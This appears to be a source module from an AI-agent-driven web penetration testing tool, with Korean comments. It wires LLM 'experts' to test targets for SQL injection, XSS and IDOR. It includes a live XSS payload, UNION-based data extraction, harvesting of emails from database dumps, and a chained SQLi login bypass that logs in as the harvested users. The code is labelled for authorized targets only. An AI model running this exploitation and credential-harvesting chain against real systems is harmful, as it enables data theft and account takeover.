"""guided_runner — GuidedCoordinator 를 실제 recon 프로파일에 배선하고 결과를 Finding 으로.

측정 함수(measure_fn)를 입력점에 바인딩해 spec 을 만들고, 코디네이터로 전문가를 돌린다.
CONFIRMED → 확정 Finding(0 FP: 측정 신호 기준), NEAR_MISS → near-miss Finding(검토 티어).

v1 배선: SQLi(query/json_body). XSS(브라우저 세션)·IDOR(2계정)는 spec_for 에서 None →
스킵(다음 단계에서 배선). 인가된 대상 전용.
"""

from __future__ import annotations

import time
import uuid
from typing import Any
from urllib.parse import urljoin

import requests

from ..core.finding import (SIGNAL_NEAR_MISS, VULN_IDOR, VULN_SQLI, VULN_XSS,
                            Evidence, Finding)
from ..core.urls import get_query_param, set_query_param
from ..detectors.base import target_from_input_point
from ..detectors.sqli import _summarize_response
from .coordinator import GuidedCoordinator, SharedState, build_targets
from .expert_tools import _observe, _sqli_request, _xss_observe
from .guided_specs import idor_spec, sqli_spec, xss_spec

_VULN_CONST = {"sqli": VULN_SQLI, "xss": VULN_XSS, "idor": VULN_IDOR}


def _sqli_measure(target: Any):
    def measure(value: str) -> dict:
        t0 = time.monotonic()
        try:
            r = _sqli_request(target, value)
        except Exception as exc:  # noqa: BLE001
            return {"status": 0, "length": 0, "db_error": None, "elapsed_ms": 0,
                    "summary": f"요청실패:{str(exc)[:30]}"}
        o = _observe(r, value)
        o["elapsed_ms"] = int((time.monotonic() - t0) * 1000)
        o["summary"] = _summarize_response(r.text)
        return o
    return measure


def _sqli_base_value(target: Any) -> str:
    if target.kind == "query":
        return get_query_param(target.url, target.param) or "1"
    bt = getattr(target, "body_template", None) or {}
    v = bt.get(target.param)
    return str(v) if v not in (None, "") else "1"


def _sqli_union(target: Any, session: Any):
    """결정론 UNION 추출(attach_exploit)을 guided SQLi 전문가의 'union' 행동으로 노출.
    finding 을 임시 구성해 기존 익스플로잇 엔진을 그대로 재사용 — 0 FP: 실제 추출/반영 실증이
    있을 때만 grounded_exploit.confirmed. db_error 힌트로 엔진을 추정해 테이블까지 뽑는다."""
    from ..verify.exploit import attach_exploit

    def union(db_error_hint: Any = None) -> dict:
        loc = {"url": target.url, "param": target.param,
               "method": getattr(target, "method", "GET") or "GET", "kind": target.kind,
               "body_template": getattr(target, "body_template", None)}
        f = Finding(vuln_type=VULN_SQLI, location=loc, signal="union", confidence=0.9,
                    evidence=Evidence(response_excerpt=str(db_error_hint or ""),
                                      detail={"db_error": db_error_hint}))
        try:
            attach_exploit(f, session=session)
        except Exception as exc:  # noqa: BLE001
            return {"confirmed": False, "note": f"union 실패: {str(exc)[:60]}"}
        ge = (f.evidence.detail or {}).get("grounded_exploit")
        if ge and ge.get("confirmed"):
            return {"confirmed": True, "grounded_exploit": ge, "signal": "union-extract"}
        return {"confirmed": False, "note": "UNION 반영/추출 실증 실패(반영형 아님)"}
    return union


# ---- XSS 측정(브라우저 세션) ----
def _xss_probe(session: Any, url: str, param: str):
    def probe(prefix: str) -> dict:
        marker = uuid.uuid4().hex[:8]
        tag, prop = "xp" + marker, "__" + marker
        payload = f"{prefix}<{tag}></{tag}><img src=x onerror=window.{prop}=1>"
        inject = set_query_param(url, param, payload)   # SPA fragment 도 처리
        try:
            return _xss_observe(session, inject, marker, tag, prop, prefix)
        except Exception as exc:  # noqa: BLE001
            return {"prefix": prefix, "reflected": False, "dom_parsed": False,
                    "executed": False, "error": str(exc)[:80]}
    return probe


# ---- IDOR 측정(Bearer 헤더, 2계정 + 비인증 기준) ----
def _idor_access(base_url: str):
    def access(url: str, headers: Any) -> dict:
        full = url if url.startswith("http") else urljoin(base_url.rstrip("/") + "/", url.lstrip("/"))
        try:
            r = requests.get(full, headers=headers or {}, timeout=10, allow_redirects=False)
        except Exception:  # noqa: BLE001
            return {"status": 0, "body": ""}
        return {"status": r.status_code, "body": r.text}
    return access


def _spec_for(vuln: str, ip: Any, base_url: str, session: Any, auth: list):
    if vuln == "sqli":
        t = target_from_input_point(ip, base_url)
        if t is None or t.kind not in ("query", "json_body"):
            return None                      # _sqli_request 가 처리하는 종류만
        return sqli_spec(_sqli_measure(t), base_value=_sqli_base_value(t),
                         union_fn=_sqli_union(t, session))
    if vuln == "xss":
        if session is None:
            return None                      # 브라우저 세션 필요
        t = target_from_input_point(ip, base_url)
        if t is None or t.kind != "query":
            return None
        return xss_spec(_xss_probe(session, t.url, t.param))
    if vuln == "idor":
        if len(auth or []) < 2:
            return None                      # 2계정 필요
        atk, vic = auth[0], auth[1]
        tmpl = getattr(ip, "location", "") or ""
        vid = getattr(vic, "owned_id", "") or ""
        hint = tmpl.replace("{id}", str(vid)) if ("{id}" in tmpl and vid) else tmpl
        return idor_spec(_idor_access(base_url), atk.headers, vic.headers, object_hint=hint)
    return None


# 전문가 배정 우선순위(멀티스텝 에이전트는 비싸니 실 주입면부터). 낮을수록 먼저.
_KIND_PRIORITY = {"query": 0, "json_body": 0, "form_body": 1, "api_param": 2,
                  "header": 3, "cookie": 3, "path_id": 1}


def _balanced_pick(targets: list, k: int) -> list:
    """유형(sqli/xss/idor) 균형 선발. max_targets 가 작을 때 다수 유형(예: json_body SQLi 12개)이
    예산을 독식해 다른 유형(XSS·IDOR)을 굶기는 걸 막는다. 각 유형 내부는 이미 우선순위 정렬된
    상태이므로, 유형별 큐에서 라운드로빈으로 뽑으면 '유형 균형 + 유형 내 우선순위'가 동시 성립.
    (OT 목표: XSS/SQLi/IDOR 를 각각 다룬다 — 한 유형 독식 방지가 곧 커버리지 보장.)"""
    from collections import OrderedDict, deque
    buckets: "OrderedDict[str, deque]" = OrderedDict()
    for t in targets:                                  # targets 는 우선순위 정렬된 상태로 들어옴
        buckets.setdefault(getattr(t, "vuln", "?"), deque()).append(t)
    queues = list(buckets.values())
    picked: list = []
    while len(picked) < k and any(queues):
        for q in queues:
            if q:
                picked.append(q.popleft())
                if len(picked) >= k:
                    break
    return picked


def run_guided(profile: Any, base_url: str, client: Any, session: Any = None,
               auth: list | None = None, max_steps: int = 6, max_targets: int = 12,
               share: bool = True, verbose: bool = False) -> tuple[list, list, Any]:
    """프로파일 입력점 → 하이브리드 전문가 조사 → (확정 findings, near-miss findings, CoordResult).

    멀티스텝 에이전트는 비싸므로 max_targets 로 상한(실 주입면=query/json_body 우선 배정).
    session(XSS 브라우저)·auth(IDOR 2계정) 있으면 해당 종류도 배선, 없으면 그 종류는 스킵.
    """
    auth = auth or []
    targets = build_targets(getattr(profile, "input_points", []),
                            lambda v, ip: _spec_for(v, ip, base_url, session, auth))
    targets.sort(key=lambda t: _KIND_PRIORITY.get(getattr(t.meta, "kind", ""), 5))
    if max_targets and len(targets) > max_targets:
        targets = _balanced_pick(targets, max_targets)   # 유형 균형(SQLi 독식 방지 → XSS/IDOR 보장)
    res = GuidedCoordinator(client, max_steps=max_steps, verbose=verbose).run(targets)
    findings = [_to_finding(t, r, base_url) for t, r in res.confirmed]
    near = [_to_near_miss(t, r, base_url) for t, r in res.review]
    # 교차공유: SQLi 전문가 발견(이메일/자격증명) → 로그인 전문가가 소비(그 유저로 로그인 확정)
    res.shared = SharedState()
    if share:
        try:
            cross_share(findings, res.shared, session=session, verbose=verbose)
        except Exception as exc:  # noqa: BLE001
            if verbose:
                print(f"[교차공유] 건너뜀: {str(exc)[:80]}")
    return findings, near, res


def _default_dump(f: Finding, session: Any) -> dict:
    """확정 SQLi 에서 자격증명/이메일 추출(UNION 덤프 → 이메일 수확).

    SQLi UNION 덤프는 순수 HTTP(requests) 라 session=None 으로 호출한다 — 브라우저 세션을
    넘기면 덤프가 비는 문제(실측). session 인자는 호환용으로만 둔다.
    """
    from ..verify.exploit import attach_exploit, harvest_emails
    # 공유 주스숍은 부하 중 UNION 덤프가 간헐적으로 빈다 → 샘플 비면 몇 번 재시도(플래키 완화).
    emails: list = []
    for _ in range(3):
        try:
            attach_exploit(f, session=None)
        except Exception:  # noqa: BLE001
            pass
        ge = (f.evidence.detail or {}).get("grounded_exploit", {}) or {}
        sample = str(ge.get("sample", "")) + " " + str(ge.get("extracted", ""))
        emails = harvest_emails(sample)
        if emails:
            break
    return {"emails": emails}


def cross_share(findings: list, shared: SharedState, session: Any = None,
                dump_fn: Any = None, login_fn: Any = None, verbose: bool = False) -> SharedState:
    """교차공유: 확정 SQLi 가 발견한 이메일/자격증명을 → 로그인 SQLi 전문가가 소비.

    1) 확정 SQLi 에서 이메일 추출(dump_fn) → shared.emails.
    2) 로그인 SQLi(json_body)에 그 이메일로 타깃 로그인우회 시도(login_fn) → '그 유저로 로그인' 확정.
    dump_fn/login_fn 은 테스트용 주입 가능(기본은 실제 exploit 함수).
    """
    if not findings:
        return shared
    if dump_fn is None:
        dump_fn = lambda f: _default_dump(f, session)  # noqa: E731
    if login_fn is None:
        from ..verify.exploit import attach_targeted_auth_bypass
        login_fn = lambda f, emails: attach_targeted_auth_bypass(f, emails)  # noqa: E731

    sqli = [f for f in findings if f.vuln_type == VULN_SQLI]
    if verbose:
        print(f"[교차공유] 확정 SQLi {len(sqli)}건에서 자격증명/이메일 추출 시도...")
    for f in sqli:                                   # 1) 추출
        try:
            got = set(dump_fn(f).get("emails", []))
        except Exception as exc:  # noqa: BLE001
            got = set()
            if verbose:
                print(f"[교차공유]   덤프 실패({(f.location or {}).get('url','')}): {str(exc)[:60]}")
        if verbose and got:
            print(f"[교차공유]   {(f.location or {}).get('param','')} → 이메일 {sorted(got)}")
        shared.emails |= got
    if verbose and not shared.emails:
        print("[교차공유] 추출된 이메일 없음(덤프가 비었거나 UNION 미반영)")
    if shared.emails:
        if verbose:
            print(f"[교차공유] SQLi 가 발견한 이메일 {len(shared.emails)}개 → 다른 전문가에 공유")
        gained = []
        for f in sqli:                               # 2) 소비(로그인 SQLi 에 타깃 로그인)
            if (f.location or {}).get("kind") == "json_body":
                try:
                    hits = login_fn(f, sorted(shared.emails))
                except Exception:  # noqa: BLE001
                    hits = None
                if hits:
                    gained += [e for e, _ in hits]
        if gained:
            shared.notes.append(f"교차공유: SQLi 덤프 이메일로 로그인 확정 {sorted(set(gained))}")
            if verbose:
                print(f"[교차공유] 그 유저로 로그인 확정: {sorted(set(gained))}")
    return shared


def _loc(target: Any, base_url: str) -> dict:
    ip = target.meta
    t = target_from_input_point(ip, base_url)
    return {"url": t.url if t else getattr(ip, "location", ""),
            "method": (t.method if t else "GET"),
            "param": getattr(ip, "param", ""), "kind": getattr(ip, "kind", "")}


def _to_finding(target: Any, r: Any, base_url: str) -> Finding:
    meas = (r.evidence or {}).get("measurements", [])
    # 신호를 낸 측정(db_error 등)을 증거에 실어 detect_db_engine/완성형 덤프(교차공유)가 작동하게.
    sig_m = next((m for m in meas if isinstance(m, dict)
                  and (m.get("signal") or m.get("db_error"))), None) or {}
    db_err = sig_m.get("db_error")
    excerpt = (sig_m.get("summary") or r.llm_reason or "")[:200]
    detail: dict = {"hybrid_agent": True, "llm_reason": r.llm_reason,
                    "steps": r.steps, "measurements": meas[-3:]}
    if r.signal and db_err:                         # detect_db_engine 이 엔진을 알게(덤프 전제)
        detail["signals"] = {r.signal: {"errors": [db_err]}}
    ge_m = next((m for m in meas if isinstance(m, dict) and m.get("grounded_exploit")), None)
    if ge_m:                                        # UNION 실측 → proof 'UNION 데이터 추출(실측)'
        detail["grounded_exploit"] = ge_m["grounded_exploit"]
    f = Finding(
        vuln_type=_VULN_CONST.get(target.vuln, target.vuln),
        location=_loc(target, base_url),
        signal=r.signal, confidence=0.9,
        evidence=Evidence(
            request=f"하이브리드 에이전트({target.vuln}) — {r.steps}스텝",
            response_excerpt=excerpt,
            detail=detail),
        repro_steps=[f"에이전트가 측정 도구로 조사 후 {r.signal} 신호 확정"],
    )
    f.verified = True
    f.verify_note = "하이브리드 에이전트 확정(LLM 조사 + 측정 신호 교차)"
    return f


def _to_near_miss(target: Any, r: Any, base_url: str) -> Finding:
    loc = _loc(target, base_url)
    f = Finding(
        vuln_type=_VULN_CONST.get(target.vuln, target.vuln),
        location=loc, signal=SIGNAL_NEAR_MISS, confidence=0.3,
        evidence=Evidence(
            request=f"하이브리드 에이전트({target.vuln})",
            response_excerpt=(r.llm_reason or "")[:160],
            detail={"near_miss": {"why": "에이전트는 취약 의심, 측정 신호 미확정",
                                  "base_status": "-", "status": "-",
                                  "summary": (r.llm_reason or "")[:160]},
                    "triage": {"worth_review": True, "guess": target.vuln,
                               "reason": (r.llm_reason or "에이전트 의심")[:200],
                               "votes": "agent"}}),
    )
    return f
